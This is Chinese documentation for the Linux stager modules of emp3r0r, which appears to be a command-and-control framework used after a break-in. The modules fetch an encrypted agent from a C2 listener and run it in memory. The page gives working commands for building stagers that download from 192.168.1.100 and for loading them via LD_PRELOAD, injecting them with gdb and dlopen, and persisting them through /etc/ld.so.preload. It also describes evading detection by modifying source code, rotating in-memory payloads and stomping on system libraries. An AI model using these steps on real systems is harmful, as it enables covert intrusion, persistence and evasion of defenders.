# Linux Stager

emp3r0r 为 Linux 提供了两种类型的 stager：标准的 `stager` 模块和高级的 `shellcode_stager` 模块。

> [!IMPORTANT]
> **推荐方法**：`shellcode_stager` 是在 Linux 目标上运行 emp3r0r 的**强烈推荐**方式。它通过将 agent 完全加载到共享内存中，避免留下磁盘痕迹，提供了卓越的隐蔽性。
>
> **操作安全 (OpSec)**：强烈建议用户在编译前**修改 stager 源代码**（位于 `core/modules/stager/` 和 `core/modules/shellcode_stager/`）。自定义代码有助于规避静态检测和行为分析。

## 标准 Stager (`stager`)

Linux stager 是一个小型可执行文件或共享库，旨在下载并执行完整的 emp3r0r agent payload。它支持 AES 加密和压缩，以规避检测并确保安全投递。

### 特性

- **占用空间小**：下载和执行 agent 的代码极简。
- **加密**：使用 AES-128-CTR 解密 payload。
- **压缩**：支持 DEFLATE 压缩以减小 payload 大小。
- **灵活投递**：通过 HTTP 下载 payload。
- **格式**：可以构建为 ELF 可执行文件或共享对象 (`.so`)。
- **隐蔽性**：**强烈推荐**使用 `.so` 格式以实现隐蔽性。它可以加载到现有进程中或通过 `LD_PRELOAD` 执行，与独立可执行文件相比，检测难度显著增加。

### 配置

stager 通过 emp3r0r 控制台中的 `stager` 模块进行配置。

#### 选项

| 选项            | 描述                                                   | 默认值  |
| :-------------- | :----------------------------------------------------- | :------ |
| `BUILD_EXE`     | 构建为可执行文件 (`yes`) 或共享对象 (`no`)。           | `no`    |
| `ARCH`          | 目标架构 (`amd64`, `386`, `arm`, `riscv64`)。          | `amd64` |
| `DOWNLOAD_HOST` | 托管 payload 的 emp3r0r 监听器（或其反向代理）。       |         |
| `DOWNLOAD_PORT` | HTTP 服务器的端口。                                    | `8000`  |
| `DOWNLOAD_PATH` | 服务器上 payload 的路径 (例如 `/agent`), 仅用于 HTTP。 | `/`     |
| `DOWNLOAD_KEY`  | 用于加密 payload 的 AES 密钥。                         |         |
| `LISTENER_TYPE` | 监听器协议类型: `HTTP`, `TCP`, 或 `UDP`。              | `HTTP`  |

### 使用方法

1.  **启动监听器**：用 emp3r0r 监听器提供加密的 agent payload（可以做反向代理，但 stager 无法从任意服务器下载）。
2.  **配置 Stager**：
    ```bash
    stager --DOWNLOAD_HOST 192.168.1.100 --DOWNLOAD_PORT 8080 --DOWNLOAD_PATH /agent.enc --DOWNLOAD_KEY my_secret_key --BUILD_EXE no --ARCH amd64
    ```
    同时生成匹配传输配置的 agent：
    ```bash
    generate --type linux_executable --arch amd64 --cc your.domain.com
    ```
    可选：在 `emp3r0r.json` 里配置 `PreflightURL`、`PreflightIntervalMin`、`PreflightIntervalMax` 以启用条件 C2。
3.  **部署**：上传 `stager.so`（推荐）或 `stager` 到目标。
4.  **执行**：
    - **共享对象 (`.so`)**：
      - **LD_PRELOAD**（最简单）：
        ```bash
        LD_PRELOAD=./stager.so ls
        ```
      - **GDB** 注入（需要 `ptrace`）：
        ```bash
        gdb -n -q -batch -ex "attach <PID>" -ex "call dlopen(\"/path/to/stager.so\", 2)" -ex "detach" -ex "quit"
        ```
      - **语言运行时**：
        ```bash
        python3 -c 'import ctypes; ctypes.CDLL("./stager.so")'
        ```
      - **持久化**：写入 `/etc/ld.so.preload`（root），或用 `elf_patch` 给合法二进制加依赖。
    - **可执行文件**：直接运行 `./stager`

这样，stager 会在内存中解密并启动 agent；若配置了 preflight 策略，agent 会先通过条件检查再建立完整 C2 通道，提升隐蔽性。

## Shellcode Stager (`shellcode_stager`)

`shellcode_stager` 模块是一个高级多阶段 stager，它可以直接从内存加载 agent payload，类似于 Windows 上的 sRDI (Shellcode Reflective DLL Injection)。这种技术避免了将 agent 二进制文件写入磁盘，显著提高了隐蔽性。

### 特性

- **真正的多阶段架构**：
  - **Stage 0 (`stager.bin`)**：微型下载器（仅保留网络与内存分配相关 syscall）。
  - **Stage 1 (`loader.bin`)**：反射式加载器（包含 AES、DEFLATE、ELF 运行逻辑）。
- **内存加载**：直接从内存加载 ELF 二进制文件 (类似于 sRDI)。
- **加密与压缩**：Stage 1 负责 AES-CTR 解密与 DEFLATE 解压。
- **多种协议**：支持 HTTP、TCP 和 UDP 协议进行 payload 投递。
- **共享内存执行**：在共享内存空间中执行 agent，允许 stager 管理 agent 的生命周期（例如挂起和恢复）。
- **自挂起与 Payload 旋转**：agent 可以自行挂起并通知 stager 在空闲时使用新的 XOR 密钥重新加密（旋转）内存中的 payload，通过周期性旋转来规避内存扫描。
- **库覆盖 (Library Stomping)**：可以覆盖内存中现有的系统库来托管 agent/模块，完成后恢复原始映射。

### 运行流程

1. Stage 0 从监听器下载组合后的 blob 到单个可执行 `mmap` 缓冲区。
2. Stage 0 跳转到 blob 起始地址，并向 Stage 1 传递 `(base_addr, total_size)`。
3. Stage 1 使用 `STAGE1_SIZE` 计算附加 payload 的偏移。
4. Stage 1 在内存中完成解密与解压，然后 fork 并反射执行 Go ELF。

### 配置

在 emp3r0r 控制台中使用 `shellcode_stager` 模块。

#### 选项

| 选项            | 描述                                      | 默认值 |
| :-------------- | :---------------------------------------- | :----- |
| `LISTENER_TYPE` | 监听器协议类型: `HTTP`, `TCP`, 或 `UDP`。 | `HTTP` |
| `DOWNLOAD_HOST` | 下载 payload 的主机。                     |        |
| `DOWNLOAD_PORT` | 下载 payload 的端口。                     | `8000` |
| `DOWNLOAD_PATH` | 下载 payload 的路径 (仅限 HTTP)。         | `/`    |
| `DOWNLOAD_KEY`  | 解密 payload 的密钥。                     |        |

### 使用方法

1.  **启动监听器**：确保监听器提供 `loader.bin + 加密/压缩后的 agent payload`。
2.  **配置 Stager**：
    ```bash
    shellcode_stager --LISTENER_TYPE HTTP --DOWNLOAD_HOST 192.168.1.100 --DOWNLOAD_PORT 8080 --DOWNLOAD_PATH /agent.enc --DOWNLOAD_KEY my_secret_key
    ```
3.  **部署**：该模块将生成一个 shellcode payload，您可以将其注入或在目标上执行。

> [!NOTE]
> `shellcode_stager` 现在会生成两个构建产物：`stager.bin`（Stage 0）和 `loader.bin`（Stage 1）。

## 手动编译

您也可以从位于 `core/modules/stager/` 和 `core/modules/shellcode_stager/` 的源代码手动编译 stager。

```bash
cd core/modules/stager
# 如果需要，编辑 stager.c 以设置宏，或通过 make 传递
make stager_so
```
